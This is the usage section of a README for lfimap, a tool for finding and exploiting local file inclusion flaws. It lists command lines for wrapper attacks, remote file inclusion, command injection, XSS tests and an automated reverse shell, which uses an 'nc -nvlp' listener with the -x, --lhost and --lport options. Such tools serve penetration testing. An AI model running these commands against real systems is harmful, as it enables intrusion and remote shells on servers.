### Usage

```
usage: lfimap.py [-U [url]] [-F [urlfile]] [-C <cookie>] [-D <request>] [-H <header>] [-P <proxy>] [--useragent <agent>] 
                 [--referer <referer>] [--param <name>] [--no-stop] [-f] [-i] [-d] [-e] [-t] [-r] [-c] [--file] [--xss] 
                 [--info] [-a] [-x] [--lhost <lhost>] [--lport <lport>] [-wT <path>] [-wX <path>] [-wC <path>] [-v] [-h]

lfimap, Local File Inclusion discovery and exploitation tool

MANDATORY:
  -U [url]                       Specify url, Ex: "http://example.org/vuln.php?param=PWN" 
  -F [urlfile]                   Specify url wordlist (every line should have --param|'PWN'.)

GENERAL OPTIONS:
  -C <cookie>                    Specify session cookie, Ex: "PHPSESSID=1943785348b45"
  -D <request>                   Do HTTP POST value test. Ex: "param=PWN"
  -H <header>                    Specify additional HTTP header(s). Ex: "X-Forwarded-For:127.0.0.1"
  -P <proxy>                     Specify Proxy IP address. Ex: "http://127.0.0.1:8080"
  --useragent <agent>            Specify HTTP user agent
  --referer <referer>            Specify HTTP referer
  --param <name>                 Specify different test parameter value
  --no-stop                      Don't stop using same method upon findings

ATTACK TECHNIQUE:
  -f, --filter                   Attack using filter:// wrapper
  -i, --input                    Attack using input:// wrapper
  -d, --data                     Attack using data:// wrapper
  -e, --expect                   Attack using expect:// wrapper
  -t, --trunc                    Attack using path truncation with wordlist (default "short.txt")
  -r, --rfi                      Attack using remote file inclusion
  -c, --cmd                      Attack using command injection
  --file                         Attack using file:// wrapper
  --xss                          Test for reflected XSS
  --info                         Test for basic information disclosures
  -a, --all                      Use all available methods to attack

PAYLOAD OPTIONS:
  -x, --exploit                  Exploit to reverse shell if possible (Setup reverse listener first)
  --lhost <lhost>                Specify local ip address for reverse connection
  --lport <lport>                Specify local port number for reverse connection

WORDLIST OPTIONS:
  -wT <path>                     Specify wordlist for truncation test
  -wX <path>                     Specify wordlist for xss test
  -wC <path>                     Specify wordlist for command injection test

OTHER:
  -v, --verbose                  Print more detailed output when performing attacks
  -h, --help                     Print this help message
```
## Attacks

### Filter://
GET mode: `python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" -f`  
POST mode: `python3 lfimap.py -U "http://site.com/page.php" -D "page=PWN" -f`

### Input://
GET mode: `python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" -i`  
POST mode: `python3 lfimap.py -U "http://site.com/page.php" -D "page=PWN" -i`

### Data://
GET mode: `python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" -d`  
POST mode: `python3 lfimap.py -U "http://site.com/page.php" -D "page=PWN" -d`

### Expect://
GET mode: `python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" -e`  
POST mode: `python3 lfimap.py -U "http://site.com/page.php" -D "page=PWN" -e`

### File://
GET mode: `python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" --file`  
POST mode: `python3 lfimap.py -U "http://site.com/page.php" -D "page=PWN" --file`

### Path truncation with wordlist
GET mode: `python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" -t`    
POST mode: `python3 lfimap.py -U "http://site.com/page.php" -D "page=PWN" -t`

### Remote file inclusion
GET mode: `sudo python3 -U lfimap.py "http://site.com/page.php?vuln=PWN" -r --lhost IP --no-stop`  
POST mode: `sudo python3 -U lfimap.py "http://site.com/page.php" -D "page=PWN" -r  --lhost IP --no-stop`

### Command injection
GET mode: `python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" -c`  
POST mode: `python3 lfimap.py -U "http://site.com/page.php" -D "page=PWN" -c`

### Reflected XSS test
GET mode: `python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" --xss`  
POST mode: `python3 lfimap.py -U "http://site.com/page.php" -D "page=PWN" --xss`

### Attack using all available methods
GET mode: `sudo python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" -a`  
POST mode: `sudo python3 lfimap.py -U "http://site.com/page.php" -D "page=PWN" -a`

## General options

### Specify custom HTTP headers
`python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" -H "Origin: 127.0.0.1" -H "Referer: localhost`

### Specify cookie for authenticated attacks
`python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" -C "PHPSESSID=c3gpqadev85lqon7m902k44uq4"`

### Specify different User-Agent and Referer headers
`python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" --useragent "CUSTOM-UA" --referer "CUSTOM-REF"`

### Specify different testing parameter value
`python3 lfimap.py -U "http://site.com/page.php?vuln=TEST" --param=TEST`

### Automated reverse shell attack (using available program on the target system (bash/nc/php/perl/telnet/powershell)
`sudo nc -nvlp PORT`  
`sudo python3 lfimap.py -U "http://site.com/page.php?vuln=PWN" -a --lhost IP --lport PORT -x`
